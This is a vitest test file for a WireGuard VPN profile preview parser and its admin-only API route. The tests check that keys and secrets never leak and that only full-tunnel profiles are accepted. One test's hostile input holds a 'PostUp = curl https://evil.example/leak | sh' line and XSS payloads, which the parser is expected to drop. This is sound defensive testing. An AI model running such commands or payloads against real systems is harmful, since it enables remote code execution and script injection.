import { createRequire } from "node:module";
import { describe, expect, it } from "vitest";
import { previewWireguardProfile } from "@tantalar/contracts";
import { DownloadVpn, parseDownloadVpnProfile, VPN_CLIENTS, VPN_PLUGIN } from "../apps/server/src/download-vpn.js";
import { registerVpnProfilePreviewRoute } from "../apps/server/src/vpn-profile-preview-route.js";

const Fastify = createRequire(new URL("../apps/server/package.json", import.meta.url))("fastify");

const PRIVATE = `${"P".repeat(42)}Q=`;
const PRESHARED = `${"S".repeat(42)}w=`;
const PUBLIC = `${"B".repeat(42)}A=`;
const profile = (endpoint = "vpn.example.net:51820") =>
  `\uFEFF[Interface]\r\nPrivateKey = ${PRIVATE}\r\nAddress = 10.72.0.2/32, fd00::2/128\r\nDNS = 10.72.0.1\r\nMTU = 1380\r\n# account 4242 secret note\r\n[Peer]\r\nPublicKey = ${PUBLIC}\r\nPresharedKey = ${PRESHARED}\r\nEndpoint = ${endpoint}\r\nAllowedIPs = 0.0.0.0/0, ::/0\r\nPersistentKeepalive = 25\r\n`;
const FORBIDDEN = [PRIVATE, PRESHARED, PUBLIC, "secret note", "4242", "PostUp", "evil", "<img", "onerror", "javascript", "Table", "leak"];
const clean = (value: unknown) => { const json = JSON.stringify(value); for (const text of FORBIDDEN) expect(json).not.toContain(text); };

describe("previewWireguardProfile", () => {
  it("returns only validated display values and key presence", () => {
    const preview = previewWireguardProfile(profile());
    expect(preview).toEqual({
      endpoint: { host: "vpn.example.net", port: 51820 },
      addresses: ["10.72.0.2/32", "fd00::2/128"], dns: ["10.72.0.1"], allowedIps: ["0.0.0.0/0", "::/0"],
      mtu: 1380, persistentKeepalive: 25, privateKey: true, publicKey: true, presharedKey: true,
      peers: 1, hiddenLines: 1, issues: [],
    });
    clean(preview);
    expect(previewWireguardProfile(profile("[2001:db8::1]:51820")).endpoint).toEqual({ host: "2001:db8::1", port: 51820 });
  });

  it("uses a profile that the server accepts", () => {
    expect(() => parseDownloadVpnProfile(profile())).not.toThrow();
  });

  it("drops malicious values, comments, unknown settings and sections without naming them", () => {
    const hostile = [
      "# PrivateKey = leak-in-comment", "[Interface]", "PrivateKey = <img src=x onerror=alert(1)>",
      "Address = 10.0.0.2/32<img src=x onerror=alert(1)>", "DNS = 10.0.0.1, javascript:alert(1)", "MTU = 1420; PostUp = evil",
      "PostUp = curl https://evil.example/leak | sh", "Table = off", "SaveConfig = true", `${PRIVATE} = ${PRESHARED}`,
      "[Peer]", `PublicKey = ${PUBLIC}`, "PresharedKey = leak", "Endpoint = evil.example:51820 # leak", "AllowedIPs = 0.0.0.0/0",
      "[Evil leak]", `PrivateKey = ${PRIVATE}`, "no equals leak line",
    ].join("\n");
    const preview = previewWireguardProfile(hostile);
    clean(preview);
    expect(preview).toMatchObject({ endpoint: null, addresses: [], dns: [], mtu: null, privateKey: false, presharedKey: false, publicKey: true, allowedIps: ["0.0.0.0/0"] });
    expect(preview.issues).toEqual(expect.arrayContaining([
      { code: "invalid-value", field: "PrivateKey" }, { code: "invalid-value", field: "Address" }, { code: "invalid-value", field: "DNS" },
      { code: "invalid-value", field: "MTU" }, { code: "invalid-value", field: "PresharedKey" }, { code: "invalid-value", field: "Endpoint" },
      { code: "unsupported-setting" }, { code: "malformed-line" },
    ]));
    // Each issue carries only a fixed code and an allowlisted field name.
    for (const issue of preview.issues) expect(Object.keys(issue).every(key => key === "code" || key === "field")).toBe(true);
  });

  it("flags unsupported comments, line endings, section order and unreachable IPv6 DNS", () => {
    const text = profile();
    for (const invalid of [text.replace("# account", "; account"), text.replaceAll("\r\n", "\r"),
      text.slice(text.indexOf("[Peer]")) + text.slice(0, text.indexOf("[Peer]")),
      text.replace("DNS = 10.72.0.1", "DNS = fd00::1").replace(", ::/0", "")]) {
      expect(previewWireguardProfile(invalid).issues.length).toBeGreaterThan(0);
    }
  });

  it.each(["::0/0", "0::0/0", "0::/0", "0:0:0:0:0:0:0:0/0", "0000:0000:0000:0000:0000:0000:0000:0000/0"])("accepts %s as the IPv6 default route", (route) => {
    const text = profile().replace("::/0", route);
    expect.soft(previewWireguardProfile(text)).toMatchObject({ issues: [], allowedIps: ["0.0.0.0/0", "::/0"] });
    expect(parseDownloadVpnProfile(text)).toMatchObject({ ipv6: true, config: expect.stringContaining("AllowedIPs = 0.0.0.0/0, ::/0\n") });
  });

  it.each([
    "::0/0", "::/0", "0.0.0.0/0, ::0/1", "0.0.0.0/0, ::0/128", "0.0.0.0/0, ::1/0", "0.0.0.0/0, 2000::/3", "0.0.0.0/0, ::/1, 8000::/1",
    "0.0.0.0/1, 128.0.0.0/1", "0.0.0.0/1, ::0/0", "0.0.0.0/0, 10.0.0.0/8", "10.0.0.0/8, ::0/0",
  ])("still refuses %s, which is not a full tunnel", (routes) => {
    const text = profile().replace("0.0.0.0/0, ::/0", routes);
    expect(previewWireguardProfile(text).issues).toContainEqual({ code: "split-tunnel" });
    expect(() => parseDownloadVpnProfile(text)).toThrow(/full-tunnel/);
  });

  it("reports structure problems for malformed, binary, oversized and split-tunnel files", () => {
    expect(previewWireguardProfile("").issues).toEqual(expect.arrayContaining([{ code: "interface-count" }, { code: "peer-count" }, { code: "missing-required", field: "PrivateKey" }]));
    expect(previewWireguardProfile(`${profile()}[Peer]\nPublicKey = ${PUBLIC}\n`).issues).toEqual(expect.arrayContaining([{ code: "peer-count" }, { code: "duplicate-setting", field: "PublicKey" }]));
    expect(previewWireguardProfile(`[Interface]\nPrivateKey = ${PRIVATE}\u0000leak`).issues).toEqual([{ code: "not-text" }]);
    expect(previewWireguardProfile("x".repeat(70_000)).issues).toEqual([{ code: "too-large" }]);
    expect(previewWireguardProfile(42).issues).toEqual([{ code: "not-text" }]);
    expect(previewWireguardProfile(profile().replace("0.0.0.0/0, ::/0", "10.0.0.0/8")).issues).toEqual([{ code: "split-tunnel" }]);
    expect(previewWireguardProfile(profile().replace("10.72.0.2/32, fd00::2/128", "fd00::2/128")).issues).toEqual([{ code: "no-ipv4-address" }]);
    for (const bad of ["300.1.1.1/32", "10.0.0.2/33", "10.0.0.2/032", "fd00:::2/64", "10.0.0.2"]) {
      expect(previewWireguardProfile(profile().replace("10.72.0.2/32", bad)).addresses).toEqual([]);
    }
  });
});

const vpnWith = (doc: unknown, secret: (id: string) => Promise<string | null>) => new DownloadVpn({
  stateDir: "/tmp/test-vpn", platform: "darwin", restartClient: async () => {},
  documents: { get: async (owner, key) => owner === VPN_PLUGIN && key === "download-vpn-v1" ? { doc } : null, put: async () => {} },
  secrets: { get: async (_owner, id) => secret(id), set: async () => { throw new Error("preview must not write a secret"); } },
});
const profiles = [
  { profileId: "wg-old", protocol: "wireguard", endpointHost: "old.example.net" },
  { profileId: "wg-new", protocol: "wireguard", endpointHost: "new.example.net" },
];

describe("DownloadVpn.previewSavedProfile", () => {
  it("previews the profile that protected clients use, even when a newer one is saved", async () => {
    const read: string[] = [];
    const vpn = vpnWith({ version: 1, bindings: { [VPN_CLIENTS[0]]: "wg-old" }, profiles }, async id => { read.push(id); return profile(`${id}.example.net:51820`); });
    await vpn.initialize();
    const result = await vpn.previewSavedProfile();
    expect(result?.source).toBe("active");
    expect(result?.preview.endpoint?.host).toBe("wg-old.example.net");
    expect(read).toEqual(["wg-old"]);
    clean(result);
  });

  it("previews the newest saved profile when no client uses one, and returns null when none is saved", async () => {
    const vpn = vpnWith({ version: 1, bindings: {}, profiles }, async id => profile(`${id}.example.net:51820`));
    await vpn.initialize();
    expect(await vpn.previewSavedProfile()).toMatchObject({ source: "latest", preview: { endpoint: { host: "wg-new.example.net" } } });
    const empty = vpnWith({ version: 1, bindings: {}, profiles: [] }, async () => { throw new Error("must not read"); });
    await empty.initialize();
    expect(await empty.previewSavedProfile()).toBeNull();
  });

  it("fails with fixed messages that never contain secret text", async () => {
    const split = vpnWith({ version: 1, bindings: { [VPN_CLIENTS[0]]: "wg-old", [VPN_CLIENTS[1]]: "wg-new" }, profiles }, async () => profile());
    await split.initialize();
    await expect(split.previewSavedProfile()).rejects.toThrow("Several older profiles");
    const throwing = vpnWith({ version: 1, bindings: {}, profiles }, async () => { throw new Error(`decrypt failed for ${PRIVATE}`); });
    await throwing.initialize();
    const error = await throwing.previewSavedProfile().catch((caught: Error) => caught);
    expect((error as Error).message).toBe("Could not read the saved WireGuard profile.");
    const missing = vpnWith({ version: 1, bindings: {}, profiles }, async () => null);
    await missing.initialize();
    await expect(missing.previewSavedProfile()).rejects.toThrow("not available");
  });

  it("is not a VPN capability operation, so plugins cannot read the summary", async () => {
    const vpn = vpnWith({ version: 1, bindings: {}, profiles }, async () => profile());
    await vpn.initialize();
    for (const operation of ["profile-preview", "previewSavedProfile", "preview"]) {
      await expect(vpn.invoke(operation, {})).rejects.toThrow("Use VPN setup");
    }
  });
});

describe("POST /api/v1/acquisition/vpn/profile-preview", () => {
  const build = async (options: { admin?: boolean; preview?: () => Promise<unknown> }) => {
    const app = Fastify({ logger: false });
    const audits: string[] = [];
    let calls = 0;
    registerVpnProfilePreviewRoute(app, {
      requireAdmin: async (_request: unknown, reply: { code(n: number): { send(b: unknown): unknown } }) => {
        if (options.admin) return { userId: "u1", username: "admin" };
        void reply.code(403).send({ error: "forbidden" });
        return null;
      },
      audit: async (_actor: unknown, action: string) => { audits.push(action); },
      ...(options.preview ? { preview: async () => { calls++; return options.preview!() as never; } } : {}),
    });
    await app.ready();
    return { app, audits, calls: () => calls };
  };

  it("is admin only, never cached, and reads no profile for a refused request", async () => {
    const { app, calls } = await build({ admin: false, preview: async () => ({ source: "active", preview: previewWireguardProfile(profile()) }) });
    const response = await app.inject({ method: "POST", url: "/api/v1/acquisition/vpn/profile-preview" });
    expect(response.statusCode).toBe(403);
    expect(response.headers["cache-control"]).toBe("no-store");
    expect(calls()).toBe(0);
    await app.close();
  });

  it("returns the server-resolved summary, ignores any profile selector and audits the read", async () => {
    const { app, audits, calls } = await build({ admin: true, preview: async () => ({ source: "active", preview: previewWireguardProfile(profile()) }) });
    const response = await app.inject({ method: "POST", url: "/api/v1/acquisition/vpn/profile-preview?profileId=wg-other&raw=1" });
    expect(response.statusCode).toBe(200);
    expect(response.headers["cache-control"]).toBe("no-store");
    expect(response.json()).toMatchObject({ source: "active", preview: { endpoint: { host: "vpn.example.net", port: 51820 } } });
    expect(Object.keys(response.json())).toEqual(["source", "preview"]);
    clean(response.body);
    expect(calls()).toBe(1);
    expect(audits).toEqual(["acquisition.vpn.profile-previewed"]);
    expect((await app.inject({ method: "GET", url: "/api/v1/acquisition/vpn/profile-preview" })).statusCode).toBe(404);
    await app.close();
  });

  it("maps failures to fixed messages and reports a missing profile", async () => {
    const leaking = await build({ admin: true, preview: async () => { throw new Error(`parse failed near ${PRIVATE}`); } });
    const failed = await leaking.app.inject({ method: "POST", url: "/api/v1/acquisition/vpn/profile-preview" });
    expect(failed.statusCode).toBe(409);
    expect(failed.json()).toEqual({ error: "Could not preview the saved WireGuard profile." });
    expect(leaking.audits).toEqual([]);
    await leaking.app.close();
    const none = await build({ admin: true, preview: async () => null });
    const missing = await none.app.inject({ method: "POST", url: "/api/v1/acquisition/vpn/profile-preview" });
    expect(missing.statusCode).toBe(404);
    expect(missing.headers["cache-control"]).toBe("no-store");
    await none.app.close();
    const unavailable = await build({ admin: true });
    expect((await unavailable.app.inject({ method: "POST", url: "/api/v1/acquisition/vpn/profile-preview" })).statusCode).toBe(404);
    await unavailable.app.close();
  });
});
